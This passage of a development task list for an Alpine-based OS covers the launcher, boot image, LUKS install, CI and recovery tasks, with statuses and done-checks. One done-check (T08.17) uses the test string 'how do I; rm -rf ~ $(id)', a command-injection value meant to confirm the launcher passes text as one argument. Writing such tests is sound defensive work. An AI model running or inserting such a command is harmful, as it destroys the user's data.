greetd starts `session-tty` on vt1; it runs the launcher, falls back to `bash -l` if the launcher fails, and gives a shell on `M-Enter`. Needs Q08.4 answered (a); answered (b), this task is retired and D08.1 stands (new 2026-12-25, ruling 1.36). Detail and decisions: `plan/design/08-session-ui.md` (D08.10).
- Status: [~] with the worker of T08.1 since 2026-12-27, after F97 (branch task/T08.15).
- Depends: T08.1, T08.14
- Done-check: on an installed disk with an encrypted root (`test/boot-disk.sh`), after the unlock: `pgrep -t tty1 -x os-launcher` prints one pid and `head -c 4000 /dev/vcs1 | tr -d '\0'` holds the box's prompt line (`> `) and the status fields; `pgrep tmux` prints nothing; `getent passwd "$DEFAULT_USER" | cut -d: -f7` prints `/bin/bash`; after `pkill -KILL -t tty1 -x os-launcher`, within 3 s `pgrep -t tty1 -x bash` prints one pid and `/dev/vcs1` holds the one-line notice; QEMU `sendkey alt-ret` on a fresh boot leaves `bash` in the foreground of tty1 and a following `exit` brings `os-launcher` back; the serial `os.test=1` shell still answers `test/run.sh 'echo ok'`.
- Out of scope: the desktop session (T08.18); `rang session` (T08.10); the lock screen; changing the account's shell.

### T08.16 Launcher actions: install offer through `ao`, views, system rows (D08.10) [M3]
Enter on a command `ao` knows and that is not installed offers the install and runs the command after it; Enter on a view opens it; the system rows run their `rang` verbs (new 2026-12-25, ruling 1.36). Detail and decisions: `plan/design/08-session-ui.md` (D08.10).
- Status: [~] first slice merged 2026-12-26: pull request 48 squash-merged as 9a0668e (review by the other agent at 2b80195: no blocker, keep the task open for F63 and F77 with a real power action). Run 51940340998 green, log read by the orchestrator, `ci-list: 37 of 37`, `UKI identical`, launcher-actions.sh on an installed disk: the install clauses are met (install_argv from `ao which --json`, the choice line, nothing installed before `a`, htop installed and running after it, Esc installs nothing). OPEN CLAUSES after the merge: (1) a SHIPPED view: none is shipped (F63), the test installs disk.view itself; (2) every system row prints a documented argv: `session` (T08.10), `suspend` (T03.4), `keys` and `update` (T11.17) have one and no verb yet; `lock`, `log out`, `reboot`, `power off`, `display`, `network` have none named (F77); (3) the `y` of the power rows is tested on a stand-in only. The rows say so and run nothing; a test in cli fails when a verb is built and its row is not changed. Its pull request was merged without a run on top of 074576c (F68), which changes only the graphical path of the test tools; checked in the diff, the local suites pass on the combination, main's run confirms it. Confirmed on main by the same commit's run 51946863995, 37 of 37.
- Depends: T08.14, T05.6
- Done-check: on an installed disk with the network up, with `htop` absent: `rang launcher query --json htop` has a first row `"kind":"install"` with the `install_argv` that `ao which --json htop` returns; driven through tmux, typing `htop` and Enter shows the choice line `[a] install  [t] try  Esc` and `apk info -e htop` still fails; `a` runs `ao`, after which `apk info -e htop` succeeds and `capture-pane` shows htop running; `Esc` at the choice installs nothing. Typing the name of a shipped view and Enter leaves `vw run <name>` in the foreground (`pgrep -a vw`). `rang launcher query --json lock` and the same for each system row of D08.10 print the documented `rang` argv; the three power rows need a `y`.
- Out of scope: the agent row (T08.17); choosing or changing a route (area 5); `vw-gui` (T07.7).

### T08.17 Launcher agent hand-off and the `rang session` popup (D08.10) [M3]
Free text goes to the active agent only on an explicit Enter on the agent row, as one argv element; inside `rang session` the `M-Space` popup is the launcher (new 2026-12-25, ruling 1.36). Detail and decisions: `plan/design/08-session-ui.md` (D08.10).
- Status: [ ]
- Depends: T08.14, T06.8, T08.10
- Done-check: with a stub agent registered through the plug-in API that writes its arguments one per line to a file: typing `how do I; rm -rf ~ $(id)` and Enter on the agent row yields a file whose prompt is exactly that text on one line (one argv element), and nothing ran before Enter (the file did not exist); with any other row matching, the agent row is not the default (`rang launcher query --json tm` has `"default":0` on a `program` row); `rang launcher query --json '?tm'` has the agent row first; with no agent configured the row's argv is `rang agent login`; a network capture or `rang agent usage` shows no call while typing. Inside `rang session`, `tmux send-keys M-Space` opens a popup running `os-launcher` (`pgrep -a os-launcher` shows `--popup`), and choosing a fixture program adds a tmux window named after it (`tmux list-windows`).
- Out of scope: the agents and `rang agent start` themselves (area 6); the agent window on the desktop (T08.5).

### T02.14 `secureboot-hook` end-to-end on the installed system [M4]
`secureboot-hook` end-to-end on the installed system (D02.9). Detail and decisions: `plan/design/02-boot-image.md`.
- Status: [ ]
- Depends: T02.7, T09.4 (machine db key), T04.12 (redesigned installer disk layout)
- Done-check: in a QEMU disk installed with a classic layout, write `/etc/kernel-hooks.d/secureboot.conf` with `cmdline=` and the machine's `db.{crt,key}`, `apk add linux-lts` (or trigger a version bump) and confirm `/boot/efi/Alpine/linux-lts.efi` is created and `sbverify --cert db.crt` against it passes; a second kernel upgrade produces `linux-lts.efi.bak` from the first and overwrites `linux-lts.efi`; `apk del linux-lts` runs the hook's removal path without error.
- Out of scope: Secure Boot enrolment itself (T09.4).

### T02.15 mkinitfs with the `cryptsetup` feature boots a LUKS root [M2]
mkinitfs with the `cryptsetup` feature boots a LUKS root (D02.10). Detail and decisions: `plan/design/02-boot-image.md`.
- Status: [x] Done 2026-12-25, merge f0716d2 (commit 09beacc). Orchestrator re-ran on the merged tree: build all=0; `test/mkinstalled.sh` 101 s (after F22): pinned keys match (3), `features=` with cryptsetup count 1, no overlay file content on the installed root (14 checked), ESP 51.3M, root 225.2M; `test/boot-disk.sh` -> `ROOT-READY 3.0s after the passphrase, login prompt 5.4s after boot`, serial shows `cryptroot=UUID=... cryptdm=root root=/dev/mapper/root`; a wrong passphrase -> "passphrase rejected, re-prompted", never boots. Boot entry: an unsigned UKI from `efi-mkuki` at `/boot/efi/Alpine/linux-lts.efi`, the path `secureboot-hook` writes, so T02.14 only adds signing. Test helpers: `test/mkinstalled.sh` (not the installer), `test/boot-disk.sh`, qemu.py `diskboot` mode. Not verified: real UEFI hardware, a kernel upgrade on the installed system (T02.14).
- Depends: T04.12
- Note: Plan change P1 (2026-12-24): dropped T02.14 from Depends; Secure Boot is optional (ruling 1.23), so the basic LUKS boot uses an unsigned UKI through systemd-boot and T02.14 adds the signing.
- Done-check: `grep -c '^features=.*cryptsetup' /etc/mkinitfs/mkinitfs.conf` on the installed image is 1; a QEMU boot of the installed disk prompts for the LUKS passphrase on the console and reaches a shell with the ext4 root mounted at `/`, with no init script of ours in the path (verified by `grep -L` over our overlay files).
- Out of scope: TPM2.

### T02.16 Measure the firmware-trim saving of R02.7 [M3]
Measure the firmware-trim saving of R02.7: `linux-firmware-<vendor>` picks vs the `linux-firmware` meta-package. Detail and decisions: `plan/design/02-boot-image.md`.
- Status: [x] Done 2026-12-25, pull request 30 squash-merged as 15b5a49 (review by the other agent: no blocker for the measurement at b068f6b; the reviewer recounted the fixture's dependency graph: 844.1 MiB baseline firmware, then 151.2, 66.8, 23.0 and 73.1 MiB, all below 25%). Evidence: VM run 51815132140 green, log read by the orchestrator, `ci-list: 17 of 17`, firmware-trim.sh 11 ok. Measured with `apk add --simulate` on v3.25: the baseline reproduced (1020.3 MiB, 162 packages); four machine sets 199.2 to 327.4 MiB (firmware 2.7% to 17.9% of the meta-package); recorded next to R02.7. Deviation: the machine sets are written by hand, because the installer has no hardware picker (F61, task T11.20). Not verified: that each set holds every file its machine loads; the reviewer did not repeat the network simulation. Confirmed on main: run 51820827749 on 15b5a49, test and publish green (report published as e9f2a25), `ci-list: 21 of 21`, log read by the orchestrator (gen-commands.sh 54 ok, os-verify.sh 25, firmware-trim.sh 11, no FAIL line).
- Depends: T11.1 (hardware-detection picker)
- Done-check: for a fixed machine description (e.g. Intel BE200 + one GPU vendor), `apk add --simulate` with the picked vendor packages reports a total below the 1020.3 MiB baseline measured 2026-12-24, recorded in this file next to R02.7.
- Out of scope: the picker logic itself (T11.1).

### T02.17 The live medium reaches the network on real machines: card drivers and firmware (F76) [M3]
New 2026-12-26 from finding F76: the live medium of `core-hw` and `desktop` has no driver for a physical network card but e1000 and no firmware, and the installer needs the network. Detail and decisions: `plan/design/02-boot-image.md` (D02.4, R02.7).
- Status: [!] blocked 2026-12-26 by the retry budget; the owner is asked for one more run. In review as pull request 54 (9a8f3de), not to be merged before a green run. Run 51956704978 (10568a3): 43 of 43, then stopped by the limit of 60 minutes (F83). Run 51965042210 (f68b90d, with T03.9 merged in): 44 of 45, `UKI identical`, red only on `core-hw, with a network card: OS-READY in 5.1 s (under 5 s)`; core-vm took 3.1 s on that runner and 2.5 s in the run of T03.9 (core-hw 4.1 s), the same ratio of 1.64: a slow runner, finding F88. Every other clause met, log read by the orchestrator: the five cards, the firmware check, the table in D02.4; core-vm 23,656,448 bytes, under the bound of ruling 1.43, which a test now holds. Chosen: wired in the UKI, wireless in a file on the ISO checked by dm-verity (65 MB). Not verified: any real card. Review by the other agent at 9a8f3de: change requested in `net-pack` (look at the lock's result; release only what this run acquired), confirmed; being prepared, not pushed before the owner's answer. Prepared at 4e188a1 (local, not pushed): the lock's result is looked at, each failure releases only what the run acquired, `test/net-pack-steps.sh` 15 of 15 without a VM; before the push it also takes main with F87/F88.
- Depends: T02.3, T02.16
- Done-check: a table in D02.4 gives the measured cost (UKI bytes, ISO bytes, memory at OS-READY, seconds to OS-READY) of the drivers and of the firmware, for each way considered, and names the one chosen; the `core-hw` medium boots in QEMU with each of e1000e, igb, rtl8139, vmxnet3 and a USB network adapter, and each time the card is named, its driver is loaded and it gets an address; a test compares the firmware names the shipped network modules ask for (`modinfo -F firmware`) with the files on the medium and fails on one that is neither there nor in a list of exceptions with a reason; `OS-READY` stays under 5 s; the `core-vm` UKI does not change.
- Out of scope: the firmware of the installed system (T11.20); graphics and audio firmware; joining a Wi-Fi network on real hardware.

### T02.18 A kernel upgrade rebuilds the boot image of the installed system (F81) [M3]
New 2026-12-26 from finding F81: the boot image follows the kernel at every install, upgrade and removal of `linux-lts`, unsigned until T02.14 and T09.13 add the machine's key. Detail and decisions: `plan/design/02-boot-image.md` (D02.9, D02.10).
- Status: [x] done 2026-12-26: pull request 57 squash-merged as 9191ca8 (two rounds of review by the other agent, both findings resolved). Run 51982626150 on b16b222 green, 49 of 49: the eleven lines of the Done-check in `test/kernel-upgrade.sh`, the failures of each step in `test/boot-image.sh`. Not verified: real hardware, choosing the older entry by key, an upgrade through `ao`. Before: with a worker since 2026-12-26 (branch task/T02.18, stacked on task/T11.20, pull request 50, under ruling 1.42). In review 2026-12-26: pull request 57 at 15281dc, run 51970348647 green, 45 of 45, every line of the Done-check in `test/kernel-upgrade.sh`; merged locally with main (ea0b6a1) without conflict. Limits: finding F90. Review by the other agent at 15281dc: two changes requested in `templates/boot-image` (a lock around the rebuild; a failed last sync is reported as if the image had not been replaced), confirmed, with the worker. Second round at b16b222: the reviewer has both findings resolved; run 51982626150 under way. Main run 51989542089 on 9191ca8 green, 49 of 49.
- Depends: T02.15, T11.20
- Done-check: on an installed disk, replacing `linux-lts` by another version through `apk` gives a new boot image without any further command: it boots, `uname -r` is the new version and modules load; the image before it is kept beside it and can be booted; the processor's microcode is still first in the image; a rebuild that fails (no space on the ESP, a broken initramfs) leaves the image that worked and the command says so; the kernel command line is the one the installer wrote, kept in one place.
- Out of scope: signing (T02.14, T09.13); a menu for the older image beyond an entry of the boot loader.

### T02.19 The installed system speaks on the screen (F92) [M3]
New 2026-12-26 from finding F92: the kernel command line the installer writes names the screen, and the serial line only where one is wanted. Detail: `plan/design/02-boot-image.md` (D02.10).
- Status: [~] with the worker of T02.18 since 2026-12-26, after its review changes (branch task/T02.19, stacked on task/T02.18, under ruling 1.42). First CI run 51993370539 on b14b3e0 (main and F80 merged in) under way; the new test passes locally under emulation. Green, 49 of 49, log read by the orchestrator. It holds F80, so its pull request comes when F80 is on main. Pushed again as 7bbb075 (main and F80 at ad449aa merged in; its test keeps no text or picture of the entry; its case of wrong passphrases no longer types ahead), run 52008673809: the first run of F80's check with a quiet kernel. Run 52008673809 on 7bbb075 (main and F80 at ad449aa in) green, 50 of 50, with a film of 93.6 s, log read by the orchestrator. Its pull request comes once F80 is on main: F80 has moved on to 1aa9286 and conflicts in test/film_record.py and test/qemu.py; the worker takes it in then. New findings F95, F96. F80 at 1aa9286 is taken in locally (331d7fe, not pushed); the push follows the merge of F80. F80 is on main (069ed32): the worker takes it in and pushes once. In review: pull request 65; run 52022033548 on 10a2de3 (main with F80 in) under way. Review of 10a2de3: no blocker in the product; the screen test must not write its serial line to a file. It is pushed with T08.1 taken in, once that is on main. The correction and the merge with T08.1 are ready locally (22124ce, 20ca9b0); pushed when T08.1 is on main. Run 52022033548 on 10a2de3: 50 of 50, every line of test/screen.sh, a film of 16 parts and four more starts. Pushed at cc81d6b with the correction, T08.1 and F100; run 52030645353, second review asked.
- Depends: T02.18
- Done-check: a disk installed with the installer's defaults and booted with a screen shows the question for the passphrase on it (read off a picture of the screen), takes the passphrase from the keyboard and boots; the serial line asks nothing; an installation that asks for the serial console, as the tests do, works over it as today; a failed boot leaves its messages on the screen.
- Out of scope: a graphical question for the passphrase; the keyboard layout at that question (a finding if it is not the one chosen at the installation).

### T04.12 `os-data-init` for the classic layout [M2]
`os-data-init` for the classic layout (D04.12): GPT, LUKS2 (D04.3), `mkfs.ext4` on the LUKS volume, the real tree of D04.14. Detail and decisions: `plan/design/04-storage.md`.
- Status: [x] Done 2026-12-25, merge 226f8b1 (commits 7c5d434, e738df1). Orchestrator re-ran on the final tree: build all=0; `test/os-data-init.sh` 11/11 ok: refuses without `--yes` (first MiB unchanged), refuses the booted ESP, accepts a disk carrying another OS's `\EFI\BOOT\BOOTX64.EFI`, exit 0, luksDump argon2id + 2 keyslots (passphrase, generated recovery key), ext4 `LABEL="rangos-root"`, GPT PARTNAME `rangos-root`, top level home/etc/var. Extra disk is /dev/vda in the guest (the old Done-check said vdb). UKI +1.8 MiB (cryptsetup, e2fsprogs, dosfstools, sgdisk, dm-crypt modules). Orchestrator fix (F21): the worker's boot-medium check refused any disk with an EFI fallback loader, so the installer could never overwrite a disk with another OS; now the loader's `LoaderDevicePartUUID` decides, with a fallback to "our own UKI (`ID=<PRODUCT_ID>` in .osrel) or an ISO 9660 filesystem". Not verified: the PARTUUID path (the harness ESP has no partition table, so systemd-stub sets no LoaderDevicePartUUID; recorded for T11.1/T10.4 on a real USB boot), the low-RAM pbkdf branch, `--answers`.
- Depends: none
- Done-check: in a QEMU disk, `os-data-init /dev/vdb` exits 0, `cryptsetup luksDump` shows `argon2id` and 2 keyslots, `blkid /dev/mapper/root` reports `TYPE="ext4"` and `LABEL="PRODUCT_ID-root"`, `find / -maxdepth 1` (mounted) matches the top-level entries implied by D04.14.
- Out of scope: UI, TPM2, `/etc` git seed (T04.13).

### T04.13 `/etc` as a git repository, seeded at install [M2]
`/etc` as a git repository, seeded at install and kept current by `ao` (D02.11/D04.14). Detail and decisions: `plan/design/04-storage.md`.
- Status: [x] Done 2026-12-25, pull request 4 (squash). Evidence, read by the orchestrator in the log of CI run 51773054498 (4e8bea2): `test/installer.sh` all checks passed; on both boots of the installed disk `git -C /etc log` has exactly one commit (`install: <PRODUCT_ID> <VERSION_ID>`, body the sorted `apk info -v` list, 65 packages, naming git, alpine-base, linux-lts, cryptsetup, systemd-boot), `git -C /etc status` is clean, `/etc/.git` is root:root 0700 and the login user cannot read it; boot test OS-READY 2.4 s, desktop smoke PASS. Diff of the installer read by the orchestrator. Choices: the commit is made in the target chroot with the target's git (git joins the installed base set: 176.0 -> 188.1 MiB, +11 packages; the live image is unchanged); fixed identity from PRODUCT_ID kept in the repository config; objects 0600 because `shadow` is tracked; committed `/etc/.gitignore` with `resolv.conf`, `adjtime` and `<PRODUCT_ID>/secrets/` (the worker's reading of D09.8). Deviation: the test's own root boot script is added to /etc after the install, so the test asserts status shows exactly that one untracked line; the installer checks an empty status right after the commit. Not verified: status after a clean shutdown (`adjtime`), after a DHCP lease (`resolv.conf`), with the secrets directory present. Noticed, not fixed (F35).
- Depends: T04.12, T11.1
- Note: Plan change P1 (2026-12-24): was T04.12, T05.2; the `ao` half of the Done-check moved to T05.2, which now depends on this task.
- Done-check: after `installer run`, `git -C /etc log` has one commit listing the installed package set, and `git -C /etc status` is clean.
- Out of scope: `ao`'s own command surface (05).

### T04.14 Live-USB rescue path for a locked/corrupt installed root [M4]
Live-USB rescue path for a locked/corrupt installed root (ruling 1.28: "recovery is from the live USB plus `rang backup`"). Detail and decisions: `plan/design/04-storage.md`.
- Status: [ ]
- Depends: T04.12, T11.7 (USB writer)
- Done-check: booting the live/installer ISO on a disk with an existing classic install offers "unlock and repair" (runs `cryptsetup open` + `fsck.ext4` against the found `PRODUCT_ID-root` partition) without touching the installer's own erase path; `rang backup restore` run from the live session against the mounted root succeeds.
- Out of scope: an in-OS equivalent (there is none by design; the live USB *is* the recovery mechanism, ruling 1.28).

### T09.12 The project's own apk repository [M4]
The project's own apk repository (new): `abuild-keygen`-style key generation, CI signing of every package build, `apk index --sign`, and the installed image's `/etc/apk/keys/<keyname>.rsa.pub` pinning (D09.13). Detail and decisions: `plan/design/09-security.md`.
- Status: [ ]
- Depends: none
- Done-check: a test repo built and signed in CI, `apk add --repository <test-repo>` against a root with only the pinned public key installed succeeds; the same `apk add` against a root with an unrelated key, or a repo with one byte of the index flipped, fails with a signature error.
- Out of scope: the installer's own key-pinning step (T09.13); Alpine's own repo keys (unaffected).

### T09.13 `secureboot-hook` configured end-to-end by the installer [M4]
`secureboot-hook` configured end-to-end by the installer (new, D09.15): write `secureboot.conf` (`cmdline=` with D09.11's hardening parameters, `signing_cert`/`signing_key` pointing at `/etc/PRODUCT_ID/secrets/`). Detail and decisions: `plan/design/09-security.md`.
- Status: [ ]
- Depends: T09.4, T04.12
- Done-check: after `installer run`, `cat /etc/kernel-hooks.d/secureboot.conf` shows a non-empty `cmdline` and the two key paths resolving to existing files; a kernel apk operation afterwards produces a `sbverify`-clean UKI (02 T02.14 is the boot-side half of this check).
- Out of scope: Secure Boot enrolment itself (T09.4); the hook's boot-time behaviour (T02.14).

### T10.11 Recovery test [M2]
Recovery test (new, ruling 1.24/1.28; replaces the retired A/B rollback test, D10.6 item 8). Detail and decisions: `plan/design/10-quality.md`.
- Status: [x] done 2026-12-25: pull request 33 squash-merged (review by the other agent: one correction at 3de9a54, a staged bad line survived the first repair; fixed in 7ec061d and c6c53ae; no remaining blocker at c6c53ae). Evidence: VM run 51831002268 on c6c53ae green, log read by the orchestrator, `ci-list: 25 of 25`, recovery.sh 45 ok, 0 FAIL. The test runs the command blocks of docs/recovery.md verbatim over four boots: the damage (`/etc/apk/world` names no-such-package; `apk fix --simulate fails and names no-such-package`), the live medium against the disk, unlock and mount, `rang backup --root /mnt run`, both repairs (`git -C /etc checkout HEAD -- apk/world`; the hand edit), the damage staged as well (`MM apk/world`), then `the list is the committed one, no commit was added, both unrelated changes are as before (same content, same staged state), the planted files are unchanged`, and `ao htop installs again and records it`. Difference from the Done-check as worded, agreed by both agents: the check is `apk fix --simulate`, not `apk audit`, which does not read the world file. Follow-up suggested by the reviewer, not done: show `git diff --cached HEAD -- apk/world` in the page too (an index-only edit that the file cancels is invisible to `git diff HEAD`). To confirm on main's next completed run. Confirmed on main: run 51834905824 on 49a36ed, test and publish success, `ci-list: 26 of 26`, recovery.sh 45 ok; report published (gh-pages 13412b6).
- Depends: T10.2 (`--disk` boot mode), T11.1 (installer test)
- Done-check: on an installed qcow2, corrupt `/etc/apk/world` (plant a reference to a package that is not installed) so `apk audit`/`apk upgrade` fails; boot the live USB image against the same disk, run the documented recovery steps (mount, fix `/etc/apk/world` by hand or via `git -C /etc checkout`, `rang backup` verifies `/home` is still intact throughout); reboot the disk and confirm `apk audit` is clean and `/home` content (a planted test file) is unchanged.
- Out of scope: automatic/unattended recovery.

### T10.12 Ownership audit as a release gate on the installed system [M2]
Ownership audit as a release gate (Diary F15, carried forward unchanged by ruling 1.24, now checked on the installed system instead of only the live image). Detail and decisions: `plan/design/10-quality.md`.
- Status: [x] done 2026-12-25: pull request 9, squash-merged as ffa54bc after the other agent's review ("Review by Codex: no blocker on b8fe33b", comment 8064952211: it read VM run 51776755318 on the rebased head, 6,433 entries scanned as root, exactly the planted file reported, clean after removal, and exercised the gate function separately). Orchestrator's own reading: run 51775475476 before the rebase (5750 entries, empty allow-list, negative control fails the gate). Limits: the audited disk carries `doas` and a test-only rule; the desktop disk is not audited. Follow-ups: F39, F40.
- Depends: T10.2 (`--disk` boot mode)
- Done-check: on a freshly installed qcow2, `test/run.sh 'find / -xdev \! -uid 0 \! -path "/home/*"'` (`-xdev` now also needs to stay within the single root+`/home` filesystem of X21.2, not cross into `/proc`/`/sys`) prints nothing; a planted file owned by the login user outside `/home` makes the check fail (negative control), proving the assertion is live, not vacuous.
- Out of scope: boxes/sandboxes' own internal ownership (area 5's convenience boundary, not this gate's concern).

### T10.13 Graphical boot smoke test: installed disk -> sway -> Chromium on https://github.com, with screenshots [M2]
Graphical boot smoke test: installed disk -> sway -> Chromium on https://github.com, with screenshots. Detail: `plan/design/10-quality.md` (requested by the user 2026-12-25).
- Status: [x] done 2026-12-25 (merge bbd8c1d, fixes de901ae, a7da9f5, e024434). Orchestrator re-run on e024434: `test/smoke-desktop.sh --rebuild` PASS (rc 0; LUKS prompt 2.4 s and root 5.2 s from QEMU start; guest uptime sway 9.6 s, Chromium 12.7 s, page 12.7 s; DevTools url https://github.com/, title 'GitHub · ...'); a second boot of the same disk PASS (no 'Restore pages?' bubble); `--no-net` rc 1 with 'the github step failed as expected' and ERR_INTERNET_DISCONNECTED in 03-github.png; `test/boot.sh` OS-READY 1.7 s; the 3 PNGs looked at (sway + foot, Chromium on github.com, page loaded). Deviation: sway runs on the wlroots headless backend (pixman); on virtio-gpu the DRM backend gave blank frames (no virgl in the test QEMU), reasons in test/mkinstalled.sh. See F24, F25.
- Depends: T02.15, T03.12
- Done-check: `test/smoke-desktop.sh` builds an installed disk (the T02.15 helper plus `sway`, `seatd`, `foot`, `grim`, `chromium`, fonts), boots it in QEMU with `virtio-gpu` and a NIC, unlocks LUKS, starts sway as the user, opens Chromium on `https://github.com` and passes when (a) Chromium's DevTools endpoint (`--remote-debugging-port`, `/json`) lists a page whose URL is on `github.com` and whose title contains `GitHub`, and (b) `grim` screenshots are written at three moments (sway desktop, browser opened, page loaded), each a PNG of the expected size whose pixels are not all one colour; it writes `out/report/run.json` (commit, timings boot->LUKS prompt->root->sway->page loaded, sizes, pass/fail per step) next to the PNGs; a run with the network off fails at step (a) with a clear message (negative control).
- Out of scope: the full `rangos-desktop` meta package (T08.3/M5), real GPUs, X11 sessions (sway is the session, Phase 0 questionnaire; X clients would go through Xwayland), the CI wiring (T10.14).

### T10.14 CI pipeline with the VM tests and the graphical smoke test, results and screenshots published on GitHub Pages [M2]
CI pipeline with the VM tests and the graphical smoke test, results and screenshots published on GitHub Pages. Detail: `plan/design/10-quality.md` (requested by the user 2026-12-25, same publication pattern as the owner's other public projects: run reports on `gh-pages`).
- Status: [x] done 2026-12-25 (merge 96b1e97, d5900fb), one item open (below). First run on main, 51756631250: green, test job 2 min 37 s (KVM present, build, boot test, serial command, desktop smoke test), publish 43 s (gh-pages push, Pages build requested, live check passed). Orchestrator check of the live site https://gdassori.github.io/rangos/: index shows 'Latest run: 51756631250 - pass' with the 3 screenshots; runs/51756631250/03-github.png is 1280x720 and shows Chromium on github.com; its run.json: pass true, LUKS prompt 3.7 s, root 6.5 s, guest uptime sway 10.1 s, page 13.2 s. Open: a pull-request run publishing nothing is not yet seen on a real PR (the dry-run branch of the publish step is the same condition as any non-main ref). See F26.
- Depends: T10.13
- Done-check: `.github/workflows/vm.yml` (actions pinned by commit SHA, least-privilege `permissions`) runs on push and pull request: KVM probe (folds in T10.1: a runner without `/dev/kvm` is reported, not silently slow), `./build.sh check` and `all`, the boot tests and `test/smoke-desktop.sh`; it uploads `out/report/` as an artifact; a `publish` job adds the run (run.json + screenshots) to the `gh-pages` branch with a generator kept in the repo (`site/`: index = latest run with its screenshots and timings, history page of the runs, one page per run), checks the generated site (links, images present), and pushes only on `main` (dry run elsewhere); after a push it requests a Pages build (a push with `GITHUB_TOKEN` does not start one) and polls until the live site shows the new run id. Done when a run on `main` is visible at the repository's GitHub Pages URL with its screenshots, and a pull-request run publishes nothing.
- Out of scope: release artifacts and signing (T11.5), the website and docs (M6), self-hosted runners.

### T10.17 CI report v2: build history, per-test results, showcase of `vw` and the CLIs [M2]
CI report v2 on GitHub Pages. Requested by the user 2026-12-25: "migliora la CI, mostrami lo storico delle build, mostrami vw, etc." (improve the CI, show me the build history, show me vw, and so on). Detail: `plan/design/10-quality.md`, `site/`.
- Status: [x] done 2026-12-25: pull request 10 squash-merged as c6a771b after the other agent's review (changes requested, then "no blocker on 7356411"). Run 51781524383 on main (c6a771b): test and publish both success; gh-pages commit 57ee004 holds runs/51781524383 with index.html, run.json, three PNGs and eight showcase captures, and no serial.log. The orchestrator unpacked the published branch and rendered it in a browser: history.html lists 11 runs with seven trend charts and the table; the run page shows the test/ci.list table (7 of 7 pass, with durations and check counts), the showcase captures (`vw check` on three views, `rang --help`, `ao --help`, `installer help`, `installer plan`), the three desktop screenshots and the step tables; no page error, no failed request. Not verified: the page as served by GitHub Pages itself (that host and the Pages build status are both outside this session's reach; what was checked is the content of the published branch). Left: the ten runs published before this change still carry a serial.log on the site (each checked: no recovery key, no passphrase, only the unlock prompt); the showcase shows the stale help of F41 and `vw check` output until `vw run` lands (T07.3).
- Depends: T10.14
- Done-check: on a run of `main`, the published site shows (1) a history page listing every published run, newest first, with date, commit (linked), branch, pass/fail, job duration, boot and desktop timings and artifact sizes, and a trend of the timings and sizes across runs; (2) per run, the table of `test/ci.list` lines with pass/fail and duration and the count of `ok`/`FAIL` checks of each; (3) a showcase section per run with captures taken in the booted VM by a script in `test/` listed in `test/ci.list`: `vw` rendering at least two of the example views (terminal screenshot or faithful HTML render of the screen), plus `rang help`, `ao` help and `installer plan --dry-run` output; `site/check.py` validates the generated site and CI fails on a broken one; the orchestrator opens the live pages and looks at the captures.
- Out of scope: release artifacts (T11.5), the product website and docs (M6), performance budgets and gates (T10.7), rewriting older runs' data beyond what they recorded.

### T10.18 The test job in parallel parts, under 25 minutes (F83) [M2]
New 2026-12-26 from finding F83. Detail: `plan/design/10-quality.md` (D10.3), `.github/workflows/vm.yml`.
- Status: [!] blocked 2026-12-26 by the retry budget (two red runs); the owner is asked for one more run. First step merged: the limit alone, 60 to 90 minutes, pull request 52, f2cc210. Second step in review as pull request 55 (d861a54), not to be merged before a green run: one build job, five parts, a joining job. Runs: 51959967194 red (`a tmux terminal for the launcher`, F87), 51962947169 on 53adc09 green (42 of 42; 18.2 min from the first job to the last test, 53 runner minutes, against 57.4 and 60 before), 51965325159 on d861a54 red (44 of 45: core-hw OS-READY 5.4 s on a slow runner, F88). Read by the orchestrator: both reds are in tests that are on main, neither in the split. Open: the two findings; one green run on the head; a missing or cancelled part is proven by test/ci-parts-test.py only, not live. Review by the other agent at d861a54: no blocker in the code.
- Depends: T10.14, T10.17
- Done-check: a run of the workflow executes every line of the test lists exactly once, in parallel jobs that share one build of the images; from the start of the first job to the end of the last test under 25 minutes on a GitHub runner; one red test makes the run red, and a part that was cancelled or never reported too; the published page of the run has the same content as before from all parts; adding a test is still one file in `test/ci.d/`, and no part has to be chosen by hand.
- Out of scope: fewer tests, or a cache that would let an old image pass for a new one.

### T10.15 Repeatability test: machine A changed, machine B rebuilt from it, compared [M4]
Repeatability test: machine A changed, machine B rebuilt from it, compared (ruling 1.32, X22). Detail: `plan/design/00-cross-area.md` X22 and `plan/design/10-quality.md`.
- Status: [ ]
- Depends: T11.19, T05.12, T05.13
- Done-check: in CI and locally: install A, apply three `ao` changes, `rang rebuild` B from A's `/etc`; the package file hashes of A and B are equal (`apk audit` clean on both, `apk info -v` equal), `rang diff` clean on B; then `rang rollback` on A to its first generation offline and compare with a fresh install of that generation; the report goes into the T10.14 run pages.
- Out of scope: hardware differences.

### T11.19 `rang rebuild`: install a new machine from an `/etc` repository [M4]
`rang rebuild`: install a new machine from an `/etc` repository (ruling 1.32, X22). Detail: `plan/design/00-cross-area.md` X22 and `plan/design/11-distribution.md`.
- Status: [ ]
- Depends: T11.1, T05.11, T09.14
- Done-check: `installer run --from <bundle or git url>` on a blank qcow2 reproduces a machine installed and changed earlier: the same `world.lock`, the same `/etc` tree except the machine-local files of X22 (hostname asked, new UUIDs, new SSH host keys), `rang diff` clean on first boot; the source repository contains no secret (checked).
- Out of scope: user data (rang backup), dotfiles.

### T09.14 Dated snapshots of the Alpine packages in the project apk repository [M4]
Dated snapshots of the Alpine packages in the project apk repository (ruling 1.32, X22). Detail: `plan/design/00-cross-area.md` X22 and `plan/design/09-security.md`.
- Status: [ ]
- Depends: T09.12
- Done-check: a snapshot job copies every package referenced by a test lock into the project repository under `snapshots/<date>/`, signed with the project key; `apk add --repository <snapshot>` installs those exact versions with only the pinned keys; a lock written today still installs after the Alpine mirror has moved on (simulated by a mirror fixture without the old version); retention policy documented and enforced by a test.
- Out of scope: mirroring all of Alpine.

### T05.13 `rang diff`: drift of the system versus `/etc` and the lock [M2]
`rang diff`: drift of the system versus `/etc` and the lock (ruling 1.32, X22). Detail: `plan/design/00-cross-area.md` X22 and `plan/design/05-software.md`.
